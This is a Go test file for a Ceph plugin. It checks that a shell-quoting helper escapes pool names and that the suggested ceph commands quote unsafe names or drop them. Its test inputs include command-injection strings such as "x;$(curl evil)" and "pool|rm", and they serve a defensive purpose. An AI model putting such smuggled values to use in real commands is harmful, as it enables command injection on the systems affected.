package analysis

import (
	"slices"
	"strings"
	"testing"

	"github.com/mononendev/omniview-plugin-ceph/pkg/cluster"
)

func TestShellWord(t *testing.T) {
	for in, want := range map[string]string{
		"rbd":             "rbd",
		"vm-ssd.1_a":      "vm-ssd.1_a",
		"x;$(curl evil)":  `'x;$(curl evil)'`,
		"it's":            `'it'\''s'`,
		"two words":       `'two words'`,
		"*":               `'*'`,
		"-rf":             `'-rf'`,
		"":                `''`,
		"ünïcode-pool":    `'ünïcode-pool'`,
		"back`tick`":      "'back`tick`'",
		`back\slash`:      `'back\slash'`,
		"pool|rm":         `'pool|rm'`,
		"pool>out":        `'pool>out'`,
		"~home":           `'~home'`,
		"pool!history":    `'pool!history'`,
		"name#comment":    `'name#comment'`,
		"pool=x,y@z:1/2%": "pool=x,y@z:1/2%",
	} {
		got, ok := shellWord(in)
		if !ok || got != want {
			t.Errorf("shellWord(%q) = %q %v, want %q", in, got, ok, want)
		}
	}
	for _, bad := range []string{"a\nb", "a\rb", "a\x00b", "a\x1bb", "a\u202eb", "a\x7fb", "a\u2028b"} {
		if got, ok := shellWord(bad); ok {
			t.Errorf("shellWord(%q) = %q, want no command", bad, got)
		}
	}
}

// TestCommandsQuoteNames: a pool name that a shell would read as code is
// quoted in the command to copy, and a name with control characters gets no
// command at all.
func TestCommandsQuoteNames(t *testing.T) {
	snap := &cluster.Snapshot{
		Health: &cluster.Health{Status: "HEALTH_WARN", Checks: []cluster.HealthCheck{{Code: "POOL_APP_NOT_ENABLED", Severity: "HEALTH_WARN", Message: "application not enabled"}}},
		Pools:  []cluster.Pool{{ID: 1, Name: "x;$(curl evil)"}, {ID: 2, Name: "bad\nname"}, {ID: 3, Name: "plain"}},
	}
	acts := NextActions(snap, nil)
	if len(acts) != 1 {
		t.Fatalf("actions %+v", acts)
	}
	cmds := acts[0].Commands
	if !slices.Contains(cmds, `ceph osd pool application enable 'x;$(curl evil)' APPLICATION`) ||
		!slices.Contains(cmds, `ceph osd pool application enable plain APPLICATION`) {
		t.Errorf("commands %q", cmds)
	}
	for _, c := range cmds {
		if strings.Contains(c, "bad") || strings.ContainsAny(c, "<>|") {
			t.Errorf("unsafe command %q", c)
		}
	}
}
